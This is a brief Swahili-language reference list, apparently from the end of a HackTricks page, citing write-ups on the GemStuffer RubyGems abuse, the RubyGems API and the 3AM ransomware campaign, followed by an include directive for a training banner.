- [13] [JFrog Security Research – uchambuzi wa GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [RubyGems.org API – mbinu za gem na webhook](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM Yalenga Shule za Ulaya](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)

{{#include ../banners/hacktricks-training.md}}
